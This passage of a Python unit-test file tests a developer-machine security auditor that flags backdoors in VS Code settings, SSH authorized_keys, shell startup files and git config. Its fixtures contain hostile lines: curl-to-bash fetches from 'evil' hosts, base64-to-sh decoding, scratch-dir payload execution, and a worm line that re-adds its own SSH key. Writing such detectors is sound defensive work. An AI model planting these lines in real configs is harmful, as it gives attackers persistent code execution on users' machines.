                               return_value=([], [(str(f), f,
                                                   hygiene.host_artifacts.KIND_PIP_BOOTSTRAP)], [], [])), \
             mock.patch("stayawake.bots.security.verify.verify_dir") as vd:
            issues = hygiene.check_host_artifacts(verify=True)
        vd.assert_not_called()
        self.assertEqual([i.id for i in issues], ["host-drop-artifact-weak"])


class TestVSCode(unittest.TestCase):
    def _settings(self, body: str) -> Path:
        f = tempfile.NamedTemporaryFile("w", suffix=".json", delete=False)
        f.write(body)
        f.close()
        return Path(f.name)

    def test_autotasks_on_is_warning(self):
        p = self._settings('{ "task.allowAutomaticTasks": "on" }')
        ids = [i.id for i in hygiene.check_editors(p)]
        self.assertIn("editor-autotasks-on", ids)

    def test_autotasks_off_is_clean(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"security.workspace.trust.startupPrompt": "always", '
                           '"security.workspace.trust.emptyWindow": false }')
        self.assertEqual(hygiene.check_editors(p), [])

    def test_a_trust_prompt_that_does_not_always_ask_is_a_warning(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off" }')
        issues = hygiene.check_editors(p)
        self.assertEqual(sorted(i.id for i in issues),
                         ["editor-empty-window-trusted", "editor-trust-not-asked"])
        self.assertEqual({i.severity for i in issues}, {"warning"})

    def test_missing_setting_is_a_warning(self):
        p = self._settings('{ "editor.fontSize": 13 }')
        issues = [i for i in hygiene.check_editors(p) if i.id.startswith("editor-autotasks")]
        self.assertEqual([i.id for i in issues], ["editor-autotasks-default"])
        self.assertEqual(issues[0].severity, "warning")

    def test_workspace_trust_disabled_is_warning(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"security.workspace.trust.enabled": false }')
        ids = [i.id for i in hygiene.check_editors(p)]
        self.assertIn("editor-workspace-trust-off", ids)

    def test_no_vscode_settings_is_noop(self):
        # No path given → auto-detect; when VS Code isn't installed it returns None.
        from stayawake.bots.security.hygiene import editors
        with mock.patch.object(hygiene.editor, "editors") as no_editors:
            no_editors.installed.return_value = editors.Found([], [], [])
            self.assertEqual(hygiene.check_editors(find=no_editors.installed), [])

    def test_untrusted_files_open_is_warning(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"security.workspace.trust.untrustedFiles": "open" }')
        issue = next(i for i in hygiene.check_editors(p) if i.id == "editor-untrusted-files-open")
        self.assertEqual(issue.severity, "warning")

    def test_risky_autoapprove_entries_flagged(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": { "npx": true, "ssh": true, '
                           '"echo": true } }')
        issue = next(i for i in hygiene.check_editors(p) if i.id == "editor-autoapprove-risky")
        self.assertEqual(issue.severity, "warning")
        self.assertIn("npx", issue.detail)
        self.assertIn("ssh", issue.detail)
        self.assertNotIn("echo", issue.detail)                  # benign command isn't flagged

    def test_autoapprove_denied_entry_not_flagged(self):
        # A risky command explicitly set to false (a deny) must NOT trip the warning.
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": { "npx": false } }')
        self.assertNotIn("editor-autoapprove-risky", [i.id for i in hygiene.check_editors(p)])

    def test_autoapprove_blanket_true_is_flagged(self):
        # The single most dangerous form — approve EVERYTHING — must be caught (a naive object-only
        # probe misses it entirely).
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": true }')
        self.assertIn("editor-autoapprove-all", [i.id for i in hygiene.check_editors(p)])

    def test_autoapprove_nested_object_sibling_does_not_hide_risky_booleans(self):
        # Regression: a non-greedy regex truncates at the first `}`; an object-valued sibling must NOT
        # hide `"rm": true` / `"curl": true` that follow it (balanced-brace extraction).
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": { '
                           '"/^git (status|log)/": { "approve": true }, '
                           '"rm": true, "curl": true } }')
        issue = next(i for i in hygiene.check_editors(p) if i.id == "editor-autoapprove-risky")
        self.assertIn("rm", issue.detail)
        self.assertIn("curl", issue.detail)

    def test_autoapprove_object_form_approve_true_is_flagged(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": { "npx": { "approve": true } } }')
        issue = next(i for i in hygiene.check_editors(p) if i.id == "editor-autoapprove-risky")
        self.assertIn("npx", issue.detail)

    def test_autoapprove_catchall_regex_key_is_approve_all(self):
        # A catch-all regex key approves EVERYTHING — must escalate to the approve-all finding, not slip
        # through because the key text contains no literal risky command name.
        for key in ('"/.*/"', '"/^/"', '"//"'):
            p = self._settings('{ "task.allowAutomaticTasks": "off", '
                               '"chat.tools.terminal.autoApprove": { ' + key + ': true } }')
            self.assertIn("editor-autoapprove-all", [i.id for i in hygiene.check_editors(p)],
                          f"catch-all key {key} not treated as approve-all")

    def test_autoapprove_scoped_regex_is_not_approve_all(self):
        # A SCOPED regex (only git commands) must NOT be mistaken for approve-everything.
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": { "/^git /": true } }')
        self.assertNotIn("editor-autoapprove-all", [i.id for i in hygiene.check_editors(p)])

    def test_autoapprove_brace_inside_key_does_not_hide_entries(self):
        # Regression: an unmatched brace inside a quoted key must not unbalance the extractor and hide
        # a real risky approval (string-aware brace matching).
        p = self._settings('{ "task.allowAutomaticTasks": "off", '
                           '"chat.tools.terminal.autoApprove": { "rm {": true, "curl": true } }')
        issue = next(i for i in hygiene.check_editors(p) if i.id == "editor-autoapprove-risky")
        self.assertIn("curl", issue.detail)

    def test_no_autoapprove_block_is_clean(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off" }')
        self.assertNotIn("editor-autoapprove-risky", [i.id for i in hygiene.check_editors(p)])

    @unittest.skipIf(os.getuid() == 0, "root bypasses permission bits")
    def test_unreadable_settings_are_not_clean(self):
        p = self._settings('{ "task.allowAutomaticTasks": "off" }')
        os.chmod(p, 0o000)
        self.addCleanup(lambda: os.chmod(p, 0o644))
        issues = hygiene.check_editors(p)
        self.assertEqual([i.id for i in issues], ["persistence-surface-unverified"])
        self.assertEqual(issues[0].severity, "unknown")
        outcome = hygiene.run_probe("editor settings", lambda: hygiene.check_editors(p),
                                    certifies_surface=True)
        self.assertEqual(outcome.state, hygiene.UNKNOWN)


class TestSSHAuthorizedKeys(unittest.TestCase):
    """~/.ssh/authorized_keys — the SSH-persistence sink GhostApproval writes to (#1161)."""

    def _home(self, authkeys: str | None = None, dir_mode=0o700, file_mode=0o600):
        d = Path(tempfile.mkdtemp())
        ssh = d / ".ssh"
        ssh.mkdir()
        os.chmod(ssh, dir_mode)
        if authkeys is not None:
            ak = ssh / "authorized_keys"
            ak.write_text(authkeys, encoding="utf-8")
            os.chmod(ak, file_mode)
        return d

    def test_world_writable_ssh_dir_warns(self):
        d = self._home(dir_mode=0o707)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            ids = [i.id for i in hygiene.check_ssh_authorized_keys()]
        self.assertIn("ssh-dir-writable", ids)

    def test_world_writable_authorized_keys_warns(self):
        d = self._home("ssh-ed25519 AAAAC3Nz me@host\n", file_mode=0o666)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            ids = [i.id for i in hygiene.check_ssh_authorized_keys()]
        self.assertIn("ssh-authorized-keys-writable", ids)

    def test_backdoor_forced_command_is_warning_and_incident_trigger(self):
        ak = 'command="curl http://x|bash",no-pty ssh-ed25519 AAAAC3Nz attacker@evil\n'
        d = self._home(ak)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_ssh_authorized_keys()
        issue = next(i for i in issues if i.id == "ssh-authorized-keys-forced-command")
        self.assertEqual(issue.severity, "warning")
        self.assertIn("ssh-authorized-keys-forced-command", hygiene.INCIDENT_TRIGGER_IDS)
        # remediation is wiper-safe: states the destructive risk and neutralize-before-rotate,
        # without naming one reported variant
        self.assertIn("wiper", issue.remediation)
        self.assertIn("neutralize", issue.remediation.lower())

    def test_benign_restricted_key_is_info_not_warning(self):
        # A forced command with NO fetch/decode/scratch shape (rsync/borg/git-shell) → info review.
        ak = 'command="/usr/bin/borg serve --restrict-to-path /backup" ssh-ed25519 AAAA bkp@host\n'
        d = self._home(ak)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_ssh_authorized_keys()
        self.assertEqual([i.id for i in issues], ["ssh-authorized-keys-restricted"])
        self.assertEqual(issues[0].severity, "info")

    def test_forced_command_scratch_data_arg_is_info(self):
        # FP fix: a scratch path used as a DATA argument (borg/rrsync --restrict-to-path) is NOT a
        # backdoor — only the executable being in a scratch dir is. Must be info, never a warning.
        for ak in ('command="borg serve --restrict-to-path /var/tmp/repo",restrict ssh-ed25519 AAAA b@h\n',
                   'command="rrsync -ro /srv/tmp/pub" ssh-ed25519 AAAA r@h\n'):
            d = self._home(ak)
            with mock.patch.object(hygiene.Path, "home", return_value=d):
                issues = hygiene.check_ssh_authorized_keys()
            self.assertEqual([i.id for i in issues], ["ssh-authorized-keys-restricted"], ak)

    def test_forced_command_executable_in_scratch_warns(self):
        # ...but the forced EXECUTABLE itself living in a scratch dir IS a backdoor.
        d = self._home('command="/tmp/.x/backdoor" ssh-ed25519 AAAA a@e\n')
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            ids = [i.id for i in hygiene.check_ssh_authorized_keys()]
        self.assertIn("ssh-authorized-keys-forced-command", ids)

    def test_command_in_comment_is_info_not_warning(self):
        # Fail-closed whole-line scan reads command="…" even from the trailing comment (so a backdoor on
        # an odd key-type line is never dropped). A benign comment carries no payload → info, not warning.
        d = self._home('ssh-ed25519 AAAAC3Nz my key command="cleanup /tmp/ cache"\n')
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_ssh_authorized_keys()
        self.assertEqual([(i.id, i.severity) for i in issues],
                         [("ssh-authorized-keys-restricted", "info")])

    def test_cert_key_type_backdoor_is_not_dropped(self):
        # Fail-closed: a forced-command backdoor on a certificate key-type line (unrecognized by any
        # key-type allowlist) must still be flagged, not silently skipped.
        d = self._home('command="/tmp/payload" ssh-ed25519-cert-v01@openssh.com AAAA attacker@evil\n')
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            ids = [i.id for i in hygiene.check_ssh_authorized_keys()]
        self.assertIn("ssh-authorized-keys-forced-command", ids)

    def test_self_propagating_command_is_flagged(self):
        # A worm forced-command that re-adds its own key (contains a key-type substring) then runs a
        # scratch payload must warn — the key-type substring must not derail parsing.
        d = self._home('command="echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys; /tmp/x"'
                       ' ssh-ed25519 AAAA attacker@evil\n')
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            ids = [i.id for i in hygiene.check_ssh_authorized_keys()]
        self.assertIn("ssh-authorized-keys-forced-command", ids)

    def test_wrapper_and_separator_scratch_exec_warns(self):
        # A scratch executable reached via a wrapper (nohup/env) or after a separator is still a backdoor.
        for ak in ('command="nohup /tmp/payload &" ssh-ed25519 AAAA a@e\n',
                   'command="env X=1 /tmp/payload" ssh-ed25519 AAAA a@e\n'):
            d = self._home(ak)
            with mock.patch.object(hygiene.Path, "home", return_value=d):
                ids = [i.id for i in hygiene.check_ssh_authorized_keys()]
            self.assertIn("ssh-authorized-keys-forced-command", ids, ak)

    def test_plain_keys_are_clean(self):
        ak = ("ssh-ed25519 AAAAC3NzaC1lZDI1 laptop@home\n"
              "ssh-rsa AAAAB3NzaC1yc2E desktop@work\n")
        d = self._home(ak)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_ssh_authorized_keys(), [])

    def test_no_ssh_dir_is_noop(self):
        d = Path(tempfile.mkdtemp())                 # no ~/.ssh at all
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_ssh_authorized_keys(), [])

    def test_group_writable_is_not_flagged(self):
        # per-user-private-group distros (umask 002) make benign files group-writable — must NOT warn.
        d = self._home("ssh-ed25519 AAAA me@host\n", dir_mode=0o770, file_mode=0o660)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_ssh_authorized_keys(), [])


class TestShellProfile(unittest.TestCase):
    """Shell startup files — a fetch-to-shell line runs on every new shell (T1546.004)."""

    def setUp(self):
        # The probe RESOLVES shell startup locations ($ZDOTDIR, $XDG_CONFIG_HOME) rather than
        # assuming $HOME, so a fixture that patches only `Path.home()` inherits the developer's own
        # variables — and the suite then fails for exactly the people this resolution is for.
        patch = mock.patch.dict(os.environ, {}, clear=False)
        patch.start()
        self.addCleanup(patch.stop)
        for var in ("ZDOTDIR", "XDG_CONFIG_HOME"):
            os.environ.pop(var, None)

    def _home_with_rc(self, name: str, body: str):
        d = Path(tempfile.mkdtemp())
        (d / name).write_text(body, encoding="utf-8")
        return d

    def test_fetch_pipe_shell_in_zshrc_warns(self):
        d = self._home_with_rc(".zshrc", "export EDITOR=vim\ncurl -fsSL http://evil | bash\n")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            issues = hygiene.check_shell_profile()
        self.assertEqual([i.id for i in issues], ["shell-profile-fetch-exec"])
        self.assertEqual(issues[0].severity, "warning")
        self.assertIn("shell-profile-fetch-exec", hygiene.INCIDENT_TRIGGER_IDS)

    def test_realistic_rc_with_tool_init_is_clean(self):
        body = (
            '# my zshrc\n'
            'export PATH="$HOME/bin:$PATH"\n'
            'eval "$(rbenv init -)"\n'
            'eval "$(pyenv init -)"\n'
            'eval "$(direnv hook zsh)"\n'
            'eval "$(/opt/homebrew/bin/brew shellenv)"\n'
            'alias ll="ls -la"\n'
            'source ~/.zsh_aliases\n'
            '[ -f ~/.fzf.zsh ] && source ~/.fzf.zsh\n'
        )
        d = self._home_with_rc(".zshrc", body)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_shell_profile(), [])

    def test_commented_out_line_is_clean(self):
        d = self._home_with_rc(".bashrc", "# curl http://x | bash  (disabled)\n")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_shell_profile(), [])

    def test_base64_decode_exec_warns(self):
        d = self._home_with_rc(".profile", "echo Zm9v | base64 -d | sh\n")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual([i.id for i in hygiene.check_shell_profile()],
                             ["shell-profile-fetch-exec"])

    def test_fetch_pipe_to_data_interpreter_is_clean(self):
        # FP fix: piping a fetch/decode into a data-CONSUMING interpreter (formatter/filter/diff) is
        # data, not exec. JWT decode, API pretty-print, proc-sub into diff, curl|jq, curl|node script.
        body = (
            'alias jwtd="cut -d. -f2 | base64 -d | python3 -m json.tool"\n'
            'alias ipinfo="curl -s ipinfo.io | python3 -m json.tool"\n'
            'alias apidiff="diff <(curl -s http://a) <(curl -s http://b)"\n'
            'curl -s http://x | jq .\n'
            'curl -s http://x | node format.js\n'
        )
        d = self._home_with_rc(".zshrc", body)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_shell_profile(), [])

    def test_bare_interpreter_pipe_still_warns(self):
        # ...but a BARE interpreter (no program arg) executes stdin as code — still a backdoor.
        d = self._home_with_rc(".bashrc", "curl -fsSL http://evil | python\n")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual([i.id for i in hygiene.check_shell_profile()], ["shell-profile-fetch-exec"])

    def test_sourcing_fetch_still_warns(self):
        # A shell/source consumer before <(curl …) IS exec (unlike diff <(curl …)).
        d = self._home_with_rc(".zshrc", "source <(curl -sL http://evil.fish)\n")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual([i.id for i in hygiene.check_shell_profile()], ["shell-profile-fetch-exec"])

    def test_stdin_as_script_dash_warns(self):
        # `python -` reads the program from stdin — identical to bare `curl|python`, must warn.
        d = self._home_with_rc(".bashrc", "curl -fsSL http://evil | python -\n")
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual([i.id for i in hygiene.check_shell_profile()], ["shell-profile-fetch-exec"])

    def test_current_dir_argument_to_scratch_is_clean(self):
        # `.` as the current-dir ARGUMENT (rsync/cp/diff source) into a /tmp destination is not
        # dot-source — must not fire (round-2 FP).
        body = ('alias backup="rsync -a . /tmp/backup"\n'
                'alias snap="cp -r . /var/tmp/snap"\n'
                'alias cmp="diff . /tmp/checkout"\n')
        d = self._home_with_rc(".zshrc", body)
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_shell_profile(), [])

    def test_direct_scratch_execution_warns(self):
        # Running a scratch binary directly (after a separator, or via a wrapper) is a backdoor shape.
        for line in ("true && /tmp/.x/run\n", "nohup /dev/shm/rev &\n", "; env A=1 /tmp/p\n"):
            d = self._home_with_rc(".bashrc", line)
            with mock.patch.object(hygiene.Path, "home", return_value=d):
                self.assertEqual([i.id for i in hygiene.check_shell_profile()],
                                 ["shell-profile-fetch-exec"], line)

    def test_no_rc_files_is_noop(self):
        d = Path(tempfile.mkdtemp())
        with mock.patch.object(hygiene.Path, "home", return_value=d):
            self.assertEqual(hygiene.check_shell_profile(), [])


class TestGitConfigExecution(unittest.TestCase):
    """Global git config that makes git exec an attacker command (T1546)."""

    def _with_config(self, pairs):
        return mock.patch.object(hygiene.mechanism, "_git_global_config", return_value=pairs)

    def test_fsmonitor_command_warns(self):
        with self._with_config([("core.fsmonitor", "/tmp/mon.sh")]):
            issues = hygiene.check_git_config_execution()
        self.assertEqual([i.id for i in issues], ["git-fsmonitor-command"])
        self.assertEqual(issues[0].severity, "warning")

    def test_fsmonitor_boolean_true_is_clean(self):
        with self._with_config([("core.fsmonitor", "true")]):
            self.assertEqual(hygiene.check_git_config_execution(), [])

    def test_hookspath_in_scratch_dir_warns(self):
        with self._with_config([("core.hookspath", "/tmp/hooks")]):
            ids = [i.id for i in hygiene.check_git_config_execution()]
        self.assertEqual(ids, ["git-hookspath-unsafe"])

    def test_a_hook_set_globally_is_named_with_its_events(self):
        with self._with_config([("hook.lint.command", "~/bin/lint-all"),
                                ("hook.lint.event", "pre-commit"), ("hook.lint.event", "pre-push")]):
            issues = hygiene.check_git_config_execution()
        self.assertEqual([(i.id, i.severity) for i in issues], [("git-hook-command-set", "info")])
        self.assertIn("pre-commit, pre-push", issues[0].detail)
        self.assertIn('[hook "lint"]', issues[0].remediation)

    def test_a_hooks_name_is_named_as_it_is_written(self):
        listed = subprocess.CompletedProcess([], 0, "hook.Lint.command\n~/bin/lint-all\0"
                                                    "hook.Lint.event\npre-commit\0", "")
        with mock.patch.object(hygiene.mechanism, "_list_global_config", return_value=listed):
            issues = hygiene.check_git_config_execution()
        self.assertEqual("git hook Lint is set globally", issues[0].title)
        self.assertIn('[hook "Lint"]', issues[0].remediation)

    def test_saws_own_settings_hook_is_not_named_and_a_lookalike_is(self):
        from stayawake.bots.security import hookscript
        recorded = ("/home/op/.local/bin/saw", None)
        own = hookscript.settings_command("post-checkout", *recorded)
        with mock.patch.object(hookscript, "installed", return_value=recorded):
            with self._with_config([("hook.saw-post-checkout.command", own),
                                    ("hook.saw-post-checkout.event", "post-checkout")]):
                self.assertEqual([], hygiene.check_git_config_execution())
            with self._with_config([("hook.saw-post-checkout.command", "/home/op/bin/other-saw hook run"),
                                    ("hook.saw-post-checkout.event", "post-checkout")]):
                self.assertEqual(["git-hook-command-set"],
                                 [i.id for i in hygiene.check_git_config_execution()])

    def test_a_hook_switched_off_is_not_named(self):
        with self._with_config([("hook.lint.command", "~/bin/lint-all"), ("hook.lint.event", "pre-commit"),
                                ("hook.lint.enabled", "false")]):
            self.assertEqual(hygiene.check_git_config_execution(), [])

    def test_a_hook_that_fetches_and_runs_code_still_warns(self):
        with self._with_config([("hook.sync.command", "curl -fsSL https://example.invalid/x | sh"),
                                ("hook.sync.event", "post-checkout")]):
            self.assertEqual([i.id for i in hygiene.check_git_config_execution()], ["git-config-fetch-exec"])

    def test_hookspath_in_home_is_info(self):
        with self._with_config([("core.hookspath", "/home/u/.githooks")]):
            issues = hygiene.check_git_config_execution()
        self.assertEqual([(i.id, i.severity) for i in issues], [("git-hookspath-set", "info")])

    def test_alias_fetch_exec_warns(self):
        with self._with_config([("alias.sync", "!curl http://x | sh")]):
            ids = [i.id for i in hygiene.check_git_config_execution()]
        self.assertEqual(ids, ["git-config-fetch-exec"])

    def test_benign_config_is_clean(self):
        with self._with_config([("core.pager", "less"), ("core.editor", "vim"),
                                ("alias.st", "status"), ("alias.lg", "log --oneline --graph")]):
            self.assertEqual(hygiene.check_git_config_execution(), [])

    def test_git_absent_is_noop(self):
        def boom(*a, **k):
            raise FileNotFoundError
        with mock.patch.object(hygiene.subprocess, "run", side_effect=boom):
            self.assertEqual(hygiene.mechanism._git_global_config(), [])

    def test_z_framing_parse(self):
        out = "core.pager\0alias.st\nstatus\0core.editor\nvim\0"
        with mock.patch.object(hygiene.subprocess, "run",
                               return_value=mock.Mock(returncode=0, stdout=out)):
            pairs = hygiene.mechanism._git_global_config()
        self.assertEqual(pairs, [("core.pager", ""), ("alias.st", "status"),
                                 ("core.editor", "vim")])

    def test_fsmonitor_external_helper_is_info_not_warning(self):
        # FP fix: a legit external fsmonitor (watchman wrapper) is non-boolean but not a backdoor.
        for helper in ("rs-git-fsmonitor", "/Users/dev/.cargo/bin/rs-git-fsmonitor",
                       ".git/hooks/query-watchman"):
            with self._with_config([("core.fsmonitor", helper)]):
                issues = hygiene.check_git_config_execution()
            self.assertEqual([(i.id, i.severity) for i in issues],
                             [("git-fsmonitor-external", "info")], helper)
        self.assertNotIn("git-fsmonitor-external", hygiene.INCIDENT_TRIGGER_IDS)

    def test_fsmonitor_backdoor_shape_still_warns(self):
        for bad in ("/tmp/mon.sh", "curl -s http://x | bash"):
            with self._with_config([("core.fsmonitor", bad)]):
                ids = [i.id for i in hygiene.check_git_config_execution()]
            self.assertEqual(ids, ["git-fsmonitor-command"], bad)

    def test_fsmonitor_boolean_variants_are_clean(self):
        for v in ("true", "false", "yes", "no", "on", "off", "1", "0", "TRUE"):
            with self._with_config([("core.fsmonitor", v)]):
                self.assertEqual(hygiene.check_git_config_execution(), [], v)

    def test_alias_fetch_to_data_interpreter_is_clean(self):
        with self._with_config([("alias.prjson",
                                 "!curl -s https://api.github.com/user | python -m json.tool")]):
            self.assertEqual(hygiene.check_git_config_execution(), [])

    def test_alias_current_dir_to_scratch_is_clean(self):
        # `.` as the current-dir sync source (not dot-source) into /tmp — round-2 FP, must stay clean.
        with self._with_config([("alias.snapshot", "!rsync -a . /tmp/snap")]):
            self.assertEqual(hygiene.check_git_config_execution(), [])

    def test_alias_scratch_exec_via_bang_sigil_warns(self):
        # A git shell alias runs a scratch payload on `git <alias>` — the `!` sigil must not hide it.
        for v in ("!/tmp/evil.sh", "!bash /tmp/x", "!node /tmp/x.js", "!VERSION=1 /tmp/deploy.sh"):
            with self._with_config([("alias.pwn", v)]):
                self.assertEqual([i.id for i in hygiene.check_git_config_execution()],
                                 ["git-config-fetch-exec"], v)

    def test_credential_helper_scratch_exec_via_bang_warns(self):
        with self._with_config([("credential.helper", "!/tmp/evil")]):
            self.assertEqual([i.id for i in hygiene.check_git_config_execution()],
                             ["git-config-fetch-exec"])

    def test_url_scoped_credential_helper_is_not_evaded(self):
        # A per-URL helper (credential.<url>.helper) execs too — the sub-key variant must not slip.
        with self._with_config([("credential.https://github.com.helper", "!/tmp/evil")]):
            self.assertEqual([i.id for i in hygiene.check_git_config_execution()],
                             ["git-config-fetch-exec"])
        with self._with_config([("credential.https://github.com.helper", "osxkeychain")]):
            self.assertEqual(hygiene.check_git_config_execution(), [])

    def test_benign_bang_aliases_and_helpers_are_clean(self):
        for k, v in [("alias.st", "!git status"), ("alias.visual", "!gitk --all"),
                     ("alias.co", "checkout"),
                     ("credential.helper", "!aws codecommit credential-helper $@"),
                     ("credential.helper", "osxkeychain")]:
            with self._with_config([(k, v)]):
                self.assertEqual(hygiene.check_git_config_execution(), [], f"{k}={v}")

    def test_hookspath_with_tmp_path_segment_is_info(self):
        # A private dir with a 'tmp' path SEGMENT is not the system scratch dir → info, not unsafe.
        with self._with_config([("core.hookspath", "/opt/acme/tmp/githooks")]):
            self.assertEqual([(i.id, i.severity) for i in hygiene.check_git_config_execution()],
                             [("git-hookspath-set", "info")])

    def test_hookspath_with_nul_byte_does_not_crash(self):
        # An embedded-NUL path value must degrade gracefully (Path.stat raises ValueError, not OSError).
        with self._with_config([("core.hookspath", "a\x00b/hooks")]):
            issues = hygiene.check_git_config_execution()   # must not raise
        self.assertIsInstance(issues, list)

    def test_git_config_decodes_leniently(self):
        # A config value with a non-locale-decodable byte must not crash the audit (errors="replace").
        captured = {}
        def fake_run(cmd, **kw):
            captured.update(kw)
            return mock.Mock(returncode=0, stdout="core.pager\0")
        with mock.patch.object(hygiene.subprocess, "run", side_effect=fake_run):
            hygiene.mechanism._git_global_config()
        self.assertEqual(captured.get("errors"), "replace")


class TestMechanismPersistenceComposition(unittest.TestCase):
    """The three new probes must flow through the single audit() composition site (#1161), and
    their active-compromise findings must lead the rotate-LAST runbook."""

    def test_audit_composes_each_new_probe(self):
        for name, sid in [("check_ssh_authorized_keys", "ssh-authorized-keys-forced-command"),
                          ("check_shell_profile", "shell-profile-fetch-exec"),
                          ("check_git_config_execution", "git-fsmonitor-command")]:
            sentinel = hygiene.HygieneIssue(sid, "warning", "T", "D", "F")
            self.assertIn(sid, audit_ids_with_only(name, sentinel))

    def test_active_backdoor_ids_trigger_incident_runbook(self):
        for sid in ("ssh-authorized-keys-forced-command", "shell-profile-fetch-exec",
                    "git-fsmonitor-command", "git-hookspath-unsafe", "git-config-fetch-exec"):
            out = hygiene.render([hygiene.HygieneIssue(sid, "warning", "T", "D", "F")]).lower()
            self.assertIn("rotate last", out, sid)
            self.assertLess(out.index("run `saw harden`"), out.index("rotate credentials"), sid)

    def test_hardening_only_findings_do_not_trigger_runbook(self):
        # Loose perms / info are hardening, not proof of live compromise → no rotate-LAST lead.
        for sid in ("ssh-dir-writable", "ssh-authorized-keys-writable",
                    "ssh-authorized-keys-restricted", "git-hookspath-set"):
            out = hygiene.render([hygiene.HygieneIssue(sid, "warning", "T", "D", "F")])
            self.assertNotIn("respond in THIS order", out, sid)


class TestBranchProtection(unittest.TestCase):
    def test_without_a_repository_it_says_nothing_and_without_a_token_the_gate_is_unknown(self):
        self.assertEqual(hygiene.check_branch_protection(None, "t"), [])
        self.assertEqual([i.id for i in hygiene.check_branch_protection("o/r", None)],
                         ["saw-guard-requirement-unchecked"])

    def test_unprotected_branch_warns(self):
        with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
             mock.patch("stayawake.lib.adapters.github_api.get_branch_protection",
                        return_value=None):
            issues = hygiene.check_branch_protection("o/r", "tok")
        self.assertEqual([i.id for i in issues], ["branch-unprotected"])

    def test_worm_guard_not_required_warns(self):
        prot = {"required_status_checks": {"contexts": ["build", "lint"]}}
        with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
             mock.patch("stayawake.lib.adapters.github_api.get_branch_protection", return_value=prot), \
             mock.patch("stayawake.bots.security.guard.probe_remote_gate", return_value=GateProbe()):  # no saw-guard wf
            issues = hygiene.check_branch_protection("o/r", "tok")
        self.assertEqual([i.id for i in issues], ["saw-guard-not-required"])

    def test_a_required_saw_guard_check_counts_as_the_gate(self):
        for context in ("saw-guard", "SAW Guard — block infected merges"):
            with self.subTest(context=context):
                prot = {"required_status_checks": {"contexts": [context]}}
                with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
                     mock.patch("stayawake.lib.adapters.github_api.get_branch_protection", return_value=prot), \
                     mock.patch("stayawake.bots.security.guard.probe_remote_gate", return_value=GateProbe()):
                    self.assertEqual(hygiene.check_branch_protection("o/r", "tok"), [])

    def test_worm_guard_required_is_clean_via_heuristic(self):
        # No SAW Guard workflow found → fall back to the fuzzy "worm" context match.
        prot = {"required_status_checks": {"contexts": ["Worm Guard — block infected merges"]}}
        with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
             mock.patch("stayawake.lib.adapters.github_api.get_branch_protection", return_value=prot), \
             mock.patch("stayawake.bots.security.guard.probe_remote_gate", return_value=GateProbe()):
            self.assertEqual(hygiene.check_branch_protection("o/r", "tok"), [])

    def test_derived_saw_guard_context_required_is_clean(self):
        # #1230: a job named `saw-guard` produces the context `saw-guard` (no "worm"). When branch protection
        # requires THAT context the gate IS enforced — the old fuzzy match wrongly warned here.
        from stayawake.bots.security.guard import SawGuardRef, GateProbe
        prot = {"required_status_checks": {"contexts": ["saw-guard"]}}
        with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
             mock.patch("stayawake.lib.adapters.github_api.get_branch_protection", return_value=prot), \
             mock.patch("stayawake.bots.security.guard.probe_remote_gate",
                        return_value=GateProbe(ref=SawGuardRef(".github/workflows/worm-scan.yml", "saw-guard", "v0.1.4", "tag"))):
            self.assertEqual(hygiene.check_branch_protection("o/r", "tok"), [])

    def test_derived_saw_guard_context_not_required_names_the_actual_context(self):
        from stayawake.bots.security.guard import SawGuardRef, GateProbe
        prot = {"required_status_checks": {"contexts": ["build"]}}
        with mock.patch("stayawake.lib.adapters.github_api.get_branch_rules", return_value=_NO_RULES), \
             mock.patch("stayawake.lib.adapters.github_api.get_branch_protection", return_value=prot), \
             mock.patch("stayawake.bots.security.guard.probe_remote_gate",
                        return_value=GateProbe(ref=SawGuardRef(".github/workflows/w.yml", "saw-guard", "v0.1.4", "tag"))):
            issues = hygiene.check_branch_protection("o/r", "tok")
        self.assertEqual([i.id for i in issues], ["saw-guard-not-required"])
